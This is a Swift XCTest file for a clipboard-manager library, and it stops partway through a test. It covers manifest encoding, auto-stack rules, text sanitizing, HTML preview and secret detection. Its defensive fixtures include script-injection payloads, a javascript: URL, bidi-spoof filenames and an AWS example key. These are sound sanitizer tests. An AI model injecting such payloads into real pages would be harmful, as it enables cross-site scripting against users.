import Foundation
import XCTest
@testable import WinnelCore

final class Wave3CoreTests: XCTestCase {

    // MARK: - Manifest WNLM\x05 (schemaVersion = 4)

    func testManifestV5RoundTripsAllWave3FieldsAndRejectsOversizedRules() throws {
        let stackID = UUID()
        let rule1 = AutoStackRule(
            name: "GitHub Links",
            isEnabled: true,
            sourceBundleID: "com.apple.Safari",
            kind: .url,
            urlHostSuffix: "github.com",
            textContains: "pull",
            targetStackID: stackID,
            autoTags: ["github", "pr"]
        )
        let rule2 = AutoStackRule(
            name: "Xcode Errors",
            isEnabled: false,
            sourceBundleID: "com.apple.dt.Xcode",
            kind: .text,
            textContains: "error:",
            targetStackID: stackID,
            autoTags: ["xcode"]
        )
        var settings = Settings()
        settings.autoStackRules = [rule1, rule2]
        settings.allowAutoStackInRAMOnly = true
        settings.dropShelfEnabled = false
        settings.automationControlEnabled = true
        settings.automationWriteEnabled = true
        settings.automationClipboardEnabled = false
        settings.automationReadEnabled = true

        let stack = SavedStack(id: stackID, name: "Dev Links")
        let state = LibraryState(schemaVersion: LibraryState.currentSchemaVersion, items: [], stacks: [stack], settings: settings)
        let encoded = try ManifestCodec.encode(state)
        XCTAssertEqual(encoded.prefix(5), Data([0x57, 0x4E, 0x4C, 0x4D, 0x05]))

        let decoded = try ManifestCodec.decode(encoded)
        XCTAssertEqual(decoded.schemaVersion, 4)
        XCTAssertEqual(decoded.settings.autoStackRules, [rule1, rule2])
        XCTAssertEqual(decoded.settings.allowAutoStackInRAMOnly, true)
        XCTAssertEqual(decoded.settings.dropShelfEnabled, false)
        XCTAssertEqual(decoded.settings.automationControlEnabled, true)
        XCTAssertEqual(decoded.settings.automationWriteEnabled, true)
        XCTAssertEqual(decoded.settings.automationClipboardEnabled, false)
        XCTAssertEqual(decoded.settings.automationReadEnabled, true)
        XCTAssertTrue(decoded.isStructurallyValid(maxPayloadBytes: 20 * 1024 * 1024))

        // Encoding v5 state into v4 format must fail when Wave 3 fields are present.
        XCTAssertThrowsError(try ManifestCodec.encode(state, formatVersion: ManifestCodec.binaryFormatVersionV4)) { error in
            XCTAssertEqual(error as? ManifestCodecError, .corruptData)
        }

        // Encoder must enforce AutoStackRule.maxRules (32) and maxAutoTags (4) parity.
        var tooMany = state
        tooMany.settings.autoStackRules = (0..<33).map { i in
            AutoStackRule(name: "R\(i)", kind: .text, targetStackID: stackID)
        }
        XCTAssertThrowsError(try ManifestCodec.encode(tooMany)) { error in
            XCTAssertEqual(error as? ManifestCodecError, .corruptData)
        }

        var tooManyTags = state
        tooManyTags.settings.autoStackRules = [
            AutoStackRule(name: "FiveTags", kind: .text, targetStackID: stackID, autoTags: ["t1", "t2", "t3", "t4", "t5"])
        ]
        XCTAssertThrowsError(try ManifestCodec.encode(tooManyTags)) { error in
            XCTAssertEqual(error as? ManifestCodecError, .corruptData)
        }
    }

    func testSanitizeWave3LoadStateRescuesInvalidAndDuplicateAutoStackRules() {
        let stackID = UUID()
        let dupID = UUID()
        let validRule = AutoStackRule(id: dupID, name: "Valid", urlHostSuffix: "https://GitHub.com/foo", targetStackID: stackID, autoTags: ["Dev", "dev"])
        let dupRule = AutoStackRule(id: dupID, name: "Duplicate", kind: .text, targetStackID: stackID)
        let emptyCriteria = AutoStackRule(name: "Empty", targetStackID: stackID)
        let emptyName = AutoStackRule(name: "   ", kind: .text, targetStackID: stackID)

        var state = LibraryState(stacks: [SavedStack(id: stackID, name: "Work")])
        state.settings.autoStackRules = [validRule, dupRule, emptyCriteria, emptyName]
        state.sanitizeWave3LoadState()

        XCTAssertEqual(state.settings.autoStackRules?.count, 1)
        XCTAssertEqual(state.settings.autoStackRules?.first?.urlHostSuffix, "github.com")
        XCTAssertEqual(state.settings.autoStackRules?.first?.autoTags, ["dev"])
        XCTAssertTrue(state.isStructurallyValid(maxPayloadBytes: 20 * 1024 * 1024))

        // Codex L5: AutoStackRule.normalized() rejects > 4 distinct normalized tags instead of silently truncating.
        let fiveTagsRule = AutoStackRule(name: "TooMany", kind: .text, targetStackID: stackID, autoTags: ["t1", "t2", "t3", "t4", "t5"])
        XCTAssertNil(fiveTagsRule.normalized(), "Rules with > 4 distinct tags must be rejected rather than truncated")
    }

    // MARK: - DisplayTextSanitizer

    func testDisplayTextSanitizerEscapesBidiAndZeroWidthSpoofsWhilePreservingEmojiZWJ() {
        let familyEmoji = "👨‍👩‍👧‍👦" // Uses U+200D ZWJ
        let zwnjSample = "می‌خواهم" // Uses U+200C ZWNJ
        let spoof = "safe\u{202E}gpj.exe\u{200B}hidden\u{FEFF}bom"

        XCTAssertEqual(DisplayTextSanitizer.escapeControls(familyEmoji), familyEmoji, "ZWJ U+200D must be preserved for compound emoji")
        XCTAssertEqual(DisplayTextSanitizer.escapeControls(zwnjSample), zwnjSample, "ZWNJ U+200C must be preserved for Indic/Persian scripts")

        let escaped = DisplayTextSanitizer.escapeControls(spoof)
        XCTAssertTrue(escaped.contains("⟦U+202E⟧"))
        XCTAssertTrue(escaped.contains("⟦U+200B⟧"))
        XCTAssertTrue(escaped.contains("⟦U+FEFF⟧"))
        XCTAssertFalse(escaped.unicodeScalars.contains { $0.value == 0x202E || $0.value == 0x200B || $0.value == 0xFEFF })

        // Adversarial bidi expansion MUST enforce byte budget AFTER escaping.
        let bidiFlood = String(repeating: "\u{202E}", count: 5_000)
        let bounded = DisplayTextSanitizer.boundedEscaped(bidiFlood, maxUTF8Bytes: 256)
        XCTAssertTrue(bounded.isTruncated)
        XCTAssertLessThanOrEqual(bounded.text.utf8.count, 256)
    }

    // MARK: - CodeHighlighter

    func testCodeHighlighterDetectsLanguagesBoundsTokensAndAdaptsBacktickFences() {
        let swiftSample = """
        import Foundation
        struct Item: Sendable {
            let count = 42 // answer
            func greet() -> String { return "hello" }
        }
        """
        let highlighted = CodeHighlighter.highlight(swiftSample)
        XCTAssertEqual(highlighted.language, .swift)
        XCTAssertTrue(highlighted.isLikelyCode)
        XCTAssertTrue(highlighted.tokens.contains { $0.kind == .keyword })
        XCTAssertTrue(highlighted.tokens.contains { $0.kind == .comment })
        XCTAssertTrue(highlighted.tokens.contains { $0.kind == .string })
        XCTAssertTrue(highlighted.tokens.contains { $0.kind == .number })

        XCTAssertEqual(CodeHighlighter.detectLanguage(for: #"{"key": 123, "ok": true}"#), .json)
        XCTAssertEqual(CodeHighlighter.detectLanguage(for: "SELECT id, name FROM users WHERE active = 1"), .sql)
        XCTAssertEqual(CodeHighlighter.detectLanguage(for: "def hello(name):\n    return f'hi {name}'"), .python)
        XCTAssertEqual(CodeHighlighter.detectLanguage(for: "Just a normal everyday sentence about groceries."), .plain)

        // Adversarial 50 KiB token explosion must cap output <= 32 KiB and tokens <= 4,096 cleanly.
        let adversarial = "let " + String(repeating: "a=1+", count: 15_000)
        let advResult = CodeHighlighter.highlight(adversarial, language: .swift)
        XCTAssertTrue(advResult.isTruncated)
        XCTAssertLessThanOrEqual(advResult.displayText.utf8.count, CodeHighlighter.maxDisplayUTF8Bytes)
        XCTAssertLessThanOrEqual(advResult.tokens.count, CodeHighlighter.maxTokens)

        // Adaptive backtick fencing preserves full payload (> 32 KiB) and avoids breaking on embedded fences.
        let withTriple = "```swift\nlet x = 1\n```\n" + String(repeating: "x", count: 40_000)
        let fenced = CodeHighlighter.markdownCodeBlock(for: withTriple, language: .markdown)
        XCTAssertTrue(fenced.hasPrefix("````markdown\n"))
        XCTAssertTrue(fenced.hasSuffix("\n````"))
        XCTAssertTrue(fenced.contains(withTriple), "Copy as Code Block must preserve the complete full payload")

        // Windows CRLF line endings must terminate single-line comments cleanly and detect languages properly.
        let crlfSwift = "import Foundation\r\n// first line comment\r\nlet answer = 42\r\n"
        let crlfHighlighted = CodeHighlighter.highlight(crlfSwift)
        XCTAssertEqual(crlfHighlighted.language, .swift)
        XCTAssertTrue(crlfHighlighted.tokens.contains { $0.kind == .comment && !crlfHighlighted.displayText[$0.range].contains("answer") })
        XCTAssertTrue(crlfHighlighted.tokens.contains { $0.kind == .keyword && crlfHighlighted.displayText[$0.range] == "let" })
        XCTAssertTrue(crlfHighlighted.tokens.contains { $0.kind == .number && crlfHighlighted.displayText[$0.range] == "42" })

        let crlfShell = "#!/bin/bash\r\n# shell comment\r\nexport FOO=\"ok\"\r\n"
        let crlfShellResult = CodeHighlighter.highlight(crlfShell)
        XCTAssertEqual(crlfShellResult.language, .shell)
        XCTAssertTrue(crlfShellResult.tokens.contains { $0.kind == .keyword && crlfShellResult.displayText[$0.range] == "export" })

        // Codex N1: TypeScript vs JavaScript 9-9 score tie deterministically prefers TypeScript.
        let tsJsTie = "const name: string = \"winnel\"\nconst a = 1\nconst b = 2\n"
        XCTAssertEqual(CodeHighlighter.detectLanguage(for: tsJsTie), .typescript)
    }

    // MARK: - SafeHTMLPreview

    func testSafeHTMLPreviewStripsActiveTagsAndRejectsDangerousEntities() {
        XCTAssertFalse(SafeHTMLPreview.looksLikeHTML("let items: Array<String> = []"))
        XCTAssertFalse(SafeHTMLPreview.looksLikeHTML("if a < b && c > d { return }"))

        let html = """
        <!DOCTYPE html>
        <html>
        <head><style>body { color: red; }</style><script>alert('xss')</script></head>
        <body>
          <!-- secret comment -->
          <h1>Hello &amp; Welcome</h1>
          <p>Safe&#x20;text&#0;&#7;&#xD800;&#x202E;&#x200B;&#xFEFF;end</p>
          <ul><li>First</li><li>Second</li></ul>
          <iframe src="https://evil.example">frame body</iframe>
          <svg><script>evil()</script></svg>
        </body>
        </html>
        """
        let rendered = SafeHTMLPreview.render(html)
        XCTAssertTrue(rendered.isHTML)
        XCTAssertTrue(rendered.plainText.contains("Hello & Welcome"))
        XCTAssertTrue(rendered.plainText.contains("Safe textend"))
        XCTAssertTrue(rendered.plainText.contains("• First"))
        XCTAssertTrue(rendered.plainText.contains("• Second"))
        XCTAssertFalse(rendered.plainText.contains("alert"))
        XCTAssertFalse(rendered.plainText.contains("color: red"))
        XCTAssertFalse(rendered.plainText.contains("secret comment"))
        XCTAssertFalse(rendered.plainText.contains("frame body"))
        XCTAssertFalse(rendered.plainText.contains("evil"))
        XCTAssertFalse(rendered.plainText.unicodeScalars.contains { $0.value == 0 || $0.value == 7 || $0.value == 0x202E || $0.value == 0x200B || $0.value == 0xFEFF })

        // Nested dropped containers, HTML5 raw-text `<script>` containing `<` + unmatched quotes,
        // omitted `</head>` before `<body>`, and additional invisible numeric entities.
        let malformed = """
        <html>
        <head><title>HiddenHead</title>
        <body>
          <template>outer<template>inner</template>stillHidden</template>
          <script>if (a < b) { const x = "unclosed; }</script>
          <style>.x::after { content: 'unclosed; }</style>
          <p>Visible&#x00AD;&#x2060;&#xFFF9;&#xFFFE;&#xE0001;OK</p>
        </body>
        </html>
        """
        let malformedRendered = SafeHTMLPreview.render(malformed)
        XCTAssertTrue(malformedRendered.isHTML)
        XCTAssertTrue(malformedRendered.plainText.contains("VisibleOK"), "Body after omitted </head>, nested <template>, and raw-text <script>/<style> must remain visible")
        XCTAssertFalse(malformedRendered.plainText.contains("HiddenHead"))
        XCTAssertFalse(malformedRendered.plainText.contains("outer"))
        XCTAssertFalse(malformedRendered.plainText.contains("inner"))
        XCTAssertFalse(malformedRendered.plainText.contains("stillHidden"))
        XCTAssertFalse(malformedRendered.plainText.contains("unclosed"))
        XCTAssertFalse(malformedRendered.plainText.unicodeScalars.contains { $0.value == 0x00AD || $0.value == 0x2060 || $0.value == 0xFFF9 || $0.value == 0xFFFE || $0.value == 0xE0001 })

        // Void `<embed>`, literal `<` comparisons, HTML5 non-self-closing `<script/>`, and O(N) mismatched nesting.
        let edgeHTML = """
        <html><body>
          <embed src="movie.swf"><p>AfterEmbed</p>
          <p>Check a < b and x < 5</p>
          <script/>alert('must-hide')</script><p>AfterSelfCloseScript</p>
        </body></html>
        """
        let edgeRendered = SafeHTMLPreview.render(edgeHTML)
        XCTAssertTrue(edgeRendered.plainText.contains("AfterEmbed"), "<embed> is a void element and must not suppress following body")
        XCTAssertTrue(edgeRendered.plainText.contains("a < b"), "Literal `<` comparisons must stay visible")
        XCTAssertTrue(edgeRendered.plainText.contains("x < 5"), "Literal `<` comparisons must stay visible")
        XCTAssertFalse(edgeRendered.plainText.contains("must-hide"), "<script/> must still suppress until </script>")
        XCTAssertTrue(edgeRendered.plainText.contains("AfterSelfCloseScript"))

        let selfCloseContainers = "<html><body><iframe/>hidden iframe</iframe><template/>hidden template</template><p>AfterSelfCloseContainers</p></body></html>"
        let scRendered = SafeHTMLPreview.render(selfCloseContainers)
        XCTAssertFalse(scRendered.plainText.contains("hidden iframe"), "Non-void <iframe/> must NOT self-close")
        XCTAssertFalse(scRendered.plainText.contains("hidden template"), "Non-void <template/> must NOT self-close")
        XCTAssertTrue(scRendered.plainText.contains("AfterSelfCloseContainers"))

        let deepNested = "<html><body>"
            + String(repeating: "<template>", count: 600)
            + String(repeating: "</div>", count: 1_000)
            + String(repeating: "</template>", count: 600)
            + "<p>LinearSurvives</p></body></html>"
        let linearRendered = SafeHTMLPreview.render(deepNested)
        XCTAssertTrue(linearRendered.plainText.contains("LinearSurvives"))
    }

    // MARK: - Smart Auto-Stack Policy

    func testAutoStackPolicyHostBoundariesFirstStackWinsAndMetadataCapSkip() throws {
        let stackA = UUID()
        let stackB = UUID()
        let rule1 = AutoStackRule(name: "GitHub", urlHostSuffix: "github.com", targetStackID: stackA, autoTags: ["gh", "code"])
        let rule2 = AutoStackRule(name: "All URLs", kind: .url, targetStackID: stackB, autoTags: ["web", "links", "extra1", "extra2"])

        let gistItem = ClipboardItem(
            copiedAt: Date(),
            kind: .url,
            textPreview: "https://gist.github.com/user/123",
            payloadByteCount: 64,
            fingerprint: "fp1",
            explicitURL: "https://gist.github.com/user/123"
        )
        let match = try XCTUnwrap(AutoStackPolicy.evaluate(item: gistItem, rules: [rule1, rule2], liveStackIDs: [stackA, stackB]))
        XCTAssertEqual(match.targetStackID, stackA, "First matching rule in user order must win stack selection")
        XCTAssertEqual(match.autoTags, ["gh", "code", "web", "links"], "Up to 4 unique normalized tags unioned across matching rules")

        // Strict dot-boundary host check: `notgithub.com` and `javascript://github.com` must NOT match `github.com`.
        let fakeHost = ClipboardItem(
            copiedAt: Date(),
            kind: .url,
            textPreview: "https://notgithub.com/repo",
            payloadByteCount: 64,
            fingerprint: "fp2",
            explicitURL: "https://notgithub.com/repo"
        )
        let fakeMatch = AutoStackPolicy.evaluate(item: fakeHost, rules: [rule1], liveStackIDs: [stackA])
        XCTAssertNil(fakeMatch)

        let jsURL = ClipboardItem(
            copiedAt: Date(),
            kind: .url,
            textPreview: "javascript://github.com/%0aalert(1)",
            payloadByteCount: 64,
            fingerprint: "fp3",
            explicitURL: "javascript://github.com/%0aalert(1)"
        )
        XCTAssertNil(AutoStackPolicy.evaluate(item: jsURL, rules: [rule1], liveStackIDs: [stackA]))

        // Reject host rules with ports or wildcards that could never match URLComponents.host.
        XCTAssertNil(AutoStackPolicy.normalizeHostSuffix("github.com:443"))
        XCTAssertNil(AutoStackPolicy.normalizeHostSuffix("*.github.com"))

        // Full-text evaluation beyond 2 KiB excerpt and refusal to fall back to companion textPreview for host matching.
        let longBody = String(repeating: "a", count: 3_000) + " NEEDLE_BEYOND_2K"
        let longItem = ClipboardItem(
            copiedAt: Date(),
            kind: .text,
            textPreview: String(longBody.prefix(200)),
            searchText: String(longBody.prefix(2_048)),
            payloadByteCount: longBody.utf8.count,
            fingerprint: "fp-long"
        )
        let needleRule = AutoStackRule(name: "DeepNeedle", textContains: "NEEDLE_BEYOND_2K", targetStackID: stackB)
        XCTAssertNil(AutoStackPolicy.evaluate(item: longItem, rules: [needleRule], liveStackIDs: [stackB]))
        XCTAssertEqual(
            AutoStackPolicy.evaluate(item: longItem, rules: [needleRule], liveStackIDs: [stackB], fullSearchableText: longBody)?.targetStackID,
            stackB
        )

        let companionOnlyURL = ClipboardItem(
            copiedAt: Date(),
            kind: .url,
            textPreview: "https://github.com/spoof",
            payloadByteCount: 64,
            fingerprint: "fp-companion",
            explicitURL: nil
        )
        XCTAssertNil(
            AutoStackPolicy.evaluate(item: companionOnlyURL, rules: [rule1], liveStackIDs: [stackA], authoritativeExplicitURL: nil),
            "Host matching must require authoritative public.url and never fall back to textPreview"
        )

        // Generated image display labels (`PNG image · 1200 × 800`) must NEVER trigger textContains rules.
        let imageItem = ClipboardItem(
            copiedAt: Date(),
            kind: .image,
            textPreview: "PNG image · 1200 × 800",
            searchText: "",
            payloadByteCount: 1_024,
            fingerprint: "fp-img"
        )
        let imgTextRule = AutoStackRule(name: "PNGText", textContains: "PNG", targetStackID: stackA)
        XCTAssertNil(AutoStackPolicy.evaluate(item: imageItem, rules: [imgTextRule], liveStackIDs: [stackA], fullSearchableText: ""))
        XCTAssertNil(AutoStackPolicy.evaluate(item: imageItem, rules: [imgTextRule], liveStackIDs: [stackA]))

        // File-reference display names / URLs must be evaluated by Secret Ignore Rules.
        let awsSecretConfig = SecretIgnoreConfiguration(revision: 1, presetIDs: [SecretIgnorePreset.awsAccessKeys.rawValue], customRules: [])
        let secretFilePayload = ClipPayload(
            representations: [],
            fileReferences: [FileReference(urlString: "file:///tmp/AKIAIOSFODNN7EXAMPLE.txt", displayName: "AKIAIOSFODNN7EXAMPLE.txt", availability: .available)]
        )
        XCTAssertTrue(awsSecretConfig.matches(payload: secretFilePayload))

        // Real 4 MiB aggregate metadata budget cap: item still auto-stacks while excess auto-tags are skipped gracefully.
        var cappedState = LibraryState(stacks: [SavedStack(id: stackA, name: "Capped")])
        let maxMeta = ClipboardAnnotationPolicy.maxAggregateMetadataUTF8Bytes
        // Seed pinned items with notes filling metadata up to `maxMeta - 22` bytes so one 20-byte tag
        // overhead (+16 array base + tag len + 4) cannot fit.
        let noteBody = String(repeating: "n", count: 4_000)
        var seededCount = 0
        while cappedState.wave1MetadataBytes + noteBody.utf8.count + 32 < maxMeta {
            let filler = ClipboardItem(
                copiedAt: Date(),
                kind: .text,
                textPreview: "f",
                payloadByteCount: 16,
                fingerprint: "fill-\(seededCount)",
                isPinned: true,
                note: noteBody
            )
            cappedState.items.append(filler)
            seededCount += 1
        }
        let remainder = max(0, maxMeta - cappedState.wave1MetadataBytes - 16 - 6)
        if remainder > 0 {
            cappedState.items.append(ClipboardItem(
                copiedAt: Date(),
                kind: .text,
                textPreview: "top",
                payloadByteCount: 16,
                fingerprint: "fill-top",
                isPinned: true,
                note: String(repeating: "m", count: min(remainder, ClipboardAnnotationPolicy.maxNoteUTF8Bytes))
            ))
        }
        XCTAssertLessThanOrEqual(cappedState.wave1MetadataBytes, maxMeta)
        let incomingAtCap = ClipboardItem(
            copiedAt: Date(),
            kind: .url,
            textPreview: "https://github.com/cap",
            payloadByteCount: 32,
            fingerprint: "fp-cap",
            explicitURL: "https://github.com/cap"
        )
        let capMatch = AutoStackMatch(matchedRuleIDs: [rule1.id], targetStackID: stackA, autoTags: ["too-long-tag-for-cap"])
        let capResult = try cappedState.ingest(incomingAtCap, now: Date(), autoStackMatch: capMatch)
        XCTAssertEqual(cappedState.stacks[0].memberships.map(\.itemID), [capResult.itemID], "Item must still auto-stack at 4 MiB metadata cap")
        XCTAssertTrue(cappedState.items.first(where: { $0.id == capResult.itemID })?.effectiveTags.isEmpty == true, "Excess auto-tags must be skipped gracefully at 4 MiB metadata cap")
        XCTAssertLessThanOrEqual(cappedState.wave1MetadataBytes, maxMeta)

        // Deleting a stack prunes rules targeting that stack cleanly.
        var state = LibraryState(stacks: [SavedStack(id: stackA, name: "A"), SavedStack(id: stackB, name: "B")])
        state.settings.autoStackRules = [rule1, rule2]
        _ = state.deleteStack(stackA, now: Date())
        XCTAssertEqual(state.settings.autoStackRules?.map(\.id), [rule2.id])
    }

    // MARK: - DropShelfState & Atomic Batch Insert

    func testDropShelfBoundsReservationsPurgeAndAtomicBatchInsert() throws {
        var shelf = DropShelfState()
        let payload = ClipPayload(representations: [.init(type: "public.utf8-plain-text", data: Data("hello".utf8))])

        // In-flight reservations count against the 32-entry and 64 MiB ceilings.
        let r1 = try shelf.reserve(entryCount: 31, estimatedBytes: 60 * 1024 * 1024)
        XCTAssertThrowsError(try shelf.reserve(entryCount: 2, estimatedBytes: 1)) { err in
            XCTAssertEqual(err as? DropShelfError, .shelfFull)
        }
        XCTAssertThrowsError(try shelf.reserve(entryCount: 1, estimatedBytes: 5 * 1024 * 1024)) { err in
            XCTAssertEqual(err as? DropShelfError, .totalBudgetExceeded)
        }
        shelf.releaseReservation(r1)

        // Entry exceeding per-entry captureByteLimit is rejected.
        XCTAssertThrowsError(try shelf.appendExternal(payload: payload, serializedByteCount: 2_000, captureByteLimit: 1_000)) { err in
            XCTAssertEqual(err as? DropShelfError, .entryTooLarge)
        }

        let extEntry = try shelf.appendExternal(payload: payload, serializedByteCount: 100, captureByteLimit: 20 * 1024 * 1024)
        let libItem = ClipboardItem(copiedAt: Date(), kind: .text, textPreview: "from lib", payloadByteCount: 64, fingerprint: "lib-fp")
        let libEntry = try shelf.appendLibraryReference(item: libItem)
        XCTAssertEqual(shelf.entries.count, 2)

        // Purging mismatched occurrences removes ONLY the library reference, keeping external entries.
        let purged = shelf.purgeLibraryItems(notMatching: [:])
        XCTAssertEqual(purged, 1)
        XCTAssertEqual(shelf.entries.map(\.id), [extEntry.id])

        // Re-add library entry and clearAll wipes BOTH external and library entries.
        _ = try shelf.appendLibraryReference(item: libItem)
        XCTAssertEqual(shelf.entries.count, 2)
        XCTAssertNotEqual(libEntry.id, extEntry.id)
        shelf.clearAll()
        XCTAssertTrue(shelf.isEmpty)
        XCTAssertEqual(shelf.totalAccountedBytes, 0)

        // Atomic LibraryState.insertExplicitBatch: rejects missing stack without mutating state,
        // and succeeds without updating `lastUserCopyID`.
        let stack = SavedStack(name: "Batch")
        let originalCopy = ClipboardItem(copiedAt: Date(), kind: .text, textPreview: "user copy", payloadByteCount: 50, fingerprint: "u1")
        var state = LibraryState(items: [originalCopy], stacks: [stack], lastUserCopyID: originalCopy.id)
        let newA = ClipboardItem(copiedAt: Date(), kind: .text, textPreview: "batch A", payloadByteCount: 50, fingerprint: "b1")
        let newB = ClipboardItem(copiedAt: Date(), kind: .text, textPreview: "batch B", payloadByteCount: 50, fingerprint: "b2")
        XCTAssertThrowsError(try state.insertExplicitBatch([.newItem(newA)], intoStackID: UUID(), now: Date())) { err in
            XCTAssertEqual(err as? LibraryError, .missingStack)
        }
        XCTAssertEqual(state.items.count, 1, "Failed batch insert must not partially mutate state")

        let batch = try state.insertExplicitBatch([.newItem(newA), .existingItem(originalCopy.id), .newItem(newB)], intoStackID: stack.id, now: Date())
        XCTAssertEqual(batch.insertedItemIDs, [newA.id, newB.id])
        XCTAssertEqual(state.stacks[0].memberships.map(\.itemID), [newA.id, originalCopy.id, newB.id])
        XCTAssertEqual(state.lastUserCopyID, originalCopy.id, "Explicit batch insert must NEVER overwrite lastUserCopyID")

        // Atomic new-stack creation: failure leaves ZERO orphan stack; success creates stack + members together.
        let oversized = ClipboardItem(copiedAt: Date(), kind: .text, textPreview: "huge", payloadByteCount: state.settings.captureByteLimit + 1, fingerprint: "huge")
        let stacksBefore = state.stacks.count
        XCTAssertThrowsError(try state.insertExplicitBatch([.newItem(oversized)], newStackName: "OrphanCheck", now: Date())) { err in
            XCTAssertEqual(err as? LibraryError, .captureTooLarge)
        }
        XCTAssertEqual(state.stacks.count, stacksBefore, "Failed new-stack batch insert must leave ZERO orphan stacks")

        let newC = ClipboardItem(copiedAt: Date(), kind: .text, textPreview: "batch C", payloadByteCount: 40, fingerprint: "b3")
        _ = try state.insertExplicitBatch([.newItem(newC)], newStackName: "AtomicStack", now: Date())
        XCTAssertEqual(state.stacks.last?.name, "AtomicStack")
        XCTAssertEqual(state.stacks.last?.memberships.map(\.itemID), [newC.id])

        // Save to History with recentLimit = 1 rejects mixed [existingRecent, newItem] atomically instead of deleting existingRecent.
        var tightHistory = LibraryState(items: [originalCopy], lastUserCopyID: originalCopy.id)
        tightHistory.settings.recentLimit = 1
        let newD = ClipboardItem(copiedAt: Date().addingTimeInterval(5), kind: .text, textPreview: "d", payloadByteCount: 40, fingerprint: "d1")
        XCTAssertThrowsError(try tightHistory.insertExplicitBatch([.existingItem(originalCopy.id), .newItem(newD)], intoStackID: nil, now: Date().addingTimeInterval(5))) { err in
            XCTAssertEqual(err as? LibraryError, .savedStorageFull)
        }
        XCTAssertEqual(tightHistory.items.map(\.id), [originalCopy.id], "Rejected Save to History must keep staged original intact")
        XCTAssertEqual(tightHistory.lastUserCopyID, originalCopy.id)

        // Explicit external History save with recentLimit = 1 must also protect an UNSTAGED live lastUserCopyID!
        XCTAssertThrowsError(try tightHistory.insertExplicitBatch([.newItem(newD)], intoStackID: nil, now: Date().addingTimeInterval(6))) { err in
            XCTAssertEqual(err as? LibraryError, .savedStorageFull)
        }
        XCTAssertEqual(tightHistory.items.map(\.id), [originalCopy.id], "Explicit batch insert must NEVER silently evict live lastUserCopyID")
        XCTAssertEqual(tightHistory.lastUserCopyID, originalCopy.id)

        // Codex R9 M6: Save to History must NEVER rewrite an aged-out saved-only item's original copy
        // timestamp in place (callers create a separate fresh History occurrence instead), while
        // non-aged saved-only items can restore `isRecent = true` without altering `copiedAt` or
        // `occurrenceRevision`, and aged-out `requireRecent: true` items still reject with `.missingItem`.
        let oldPinned = ClipboardItem(copiedAt: Date().addingTimeInterval(-3 * 86_400), kind: .text, textPreview: "old pin", payloadByteCount: 40, fingerprint: "oldpin", isPinned: true, isRecent: true)
        var expireRecentState = LibraryState(items: [oldPinned])
        XCTAssertThrowsError(try expireRecentState.insertExplicitBatch([.existingItem(oldPinned.id, requireRecent: true)], intoStackID: nil, now: Date())) { err in
            XCTAssertEqual(err as? LibraryError, .missingItem)
        }
        let savedOnlyOldPinned = ClipboardItem(copiedAt: Date().addingTimeInterval(-3 * 86_400), kind: .text, textPreview: "old pin", payloadByteCount: 40, fingerprint: "oldpin", isPinned: true, isRecent: false)
        var agedRestoreState = LibraryState(items: [savedOnlyOldPinned])
        XCTAssertThrowsError(try agedRestoreState.insertExplicitBatch([.existingItem(savedOnlyOldPinned.id, requireRecent: false)], intoStackID: nil, now: Date())) { err in
            XCTAssertEqual(err as? LibraryError, .invalidAnnotation)
        }
        XCTAssertEqual(agedRestoreState.items[0].copiedAt, savedOnlyOldPinned.copiedAt, "Rejected in-place aged restore must keep original copiedAt intact")
        XCTAssertFalse(agedRestoreState.items[0].isRecent)

        // Non-aged saved-only item restores `isRecent = true` while preserving exact `copiedAt` & `occurrenceRevision`!
        let freshSavedOnly = ClipboardItem(copiedAt: Date().addingTimeInterval(-60), kind: .text, textPreview: "fresh pin", payloadByteCount: 40, fingerprint: "freshpin", isPinned: true, isRecent: false, occurrenceRevision: 4)
        var freshRestoreState = LibraryState(items: [freshSavedOnly])
        _ = try freshRestoreState.insertExplicitBatch([.existingItem(freshSavedOnly.id, requireRecent: false)], intoStackID: nil, now: Date())
        XCTAssertTrue(freshRestoreState.items[0].isRecent)
        XCTAssertEqual(freshRestoreState.items[0].copiedAt, freshSavedOnly.copiedAt)
        XCTAssertEqual(freshRestoreState.items[0].occurrenceRevision, 4)

        // Claude R9 N4: Duplicate `.newItem` IDs in a single batch throw `.invalidAnnotation` instead of trapping!
        let dupID = UUID()
        let dupA = ClipboardItem(id: dupID, copiedAt: Date(), kind: .text, textPreview: "dupA", payloadByteCount: 20, fingerprint: "dupA")
        let dupB = ClipboardItem(id: dupID, copiedAt: Date(), kind: .text, textPreview: "dupB", payloadByteCount: 20, fingerprint: "dupB")
        var dupBatchState = LibraryState()
        XCTAssertThrowsError(try dupBatchState.insertExplicitBatch([.newItem(dupA), .newItem(dupB)], intoStackID: nil, now: Date())) { err in
            XCTAssertEqual(err as? LibraryError, .invalidAnnotation)
        }

        // Preferred Drop Shelf titles AND library-sourced shelf titles are uniformly bounded & bidi-sanitized.
        var titleShelf = DropShelfState()
        let hugeBidiTitle = String(repeating: "\u{202E}abc", count: 500)
        let boundedEntry = try titleShelf.appendExternal(payload: payload, serializedByteCount: 100, captureByteLimit: 10_000, title: hugeBidiTitle)
        XCTAssertLessThanOrEqual(boundedEntry.title.count, 120)
        XCTAssertLessThanOrEqual(boundedEntry.title.utf8.count, 256)
        XCTAssertFalse(boundedEntry.title.unicodeScalars.contains { $0.value == 0x202E })

        let hugeBidiLibItem = ClipboardItem(
            copiedAt: Date(),
            kind: .text,
            textPreview: hugeBidiTitle,
            payloadByteCount: 40,
            fingerprint: "libbidi",
            title: String(repeating: "\u{202E}é", count: 300)
        )
        let boundedLibEntry = try titleShelf.appendLibraryReference(item: hugeBidiLibItem)
        XCTAssertLessThanOrEqual(boundedLibEntry.title.count, 120)
        XCTAssertLessThanOrEqual(boundedLibEntry.title.utf8.count, 256)
        XCTAssertFalse(boundedLibEntry.title.unicodeScalars.contains { $0.value == 0x202E })

        // Codex H4: SecretIgnoreConfiguration evaluates BOM-marked UTF-16 under `public.text` and explicit UTF-16 flavors.
        let secretCfg = SecretIgnoreConfiguration(presetIDs: [SecretIgnorePreset.awsAccessKeys.rawValue], customRules: [])
        let utf16BOMSecret = try XCTUnwrap("AKIAIOSFODNN7EXAMPLE".data(using: .utf16))
        XCTAssertTrue(secretCfg.matches(payload: ClipPayload(representations: [.init(type: "public.text", data: utf16BOMSecret)])))
        XCTAssertTrue(secretCfg.matches(payload: ClipPayload(representations: [.init(type: "public.utf16-external-plain-text", data: utf16BOMSecret)])))
        let utf16NativeSecret = try XCTUnwrap("AKIAIOSFODNN7EXAMPLE".data(using: .utf16LittleEndian))
        XCTAssertTrue(secretCfg.matches(payload: ClipPayload(representations: [.init(type: "public.utf16-plain-text", data: utf16NativeSecret)])))

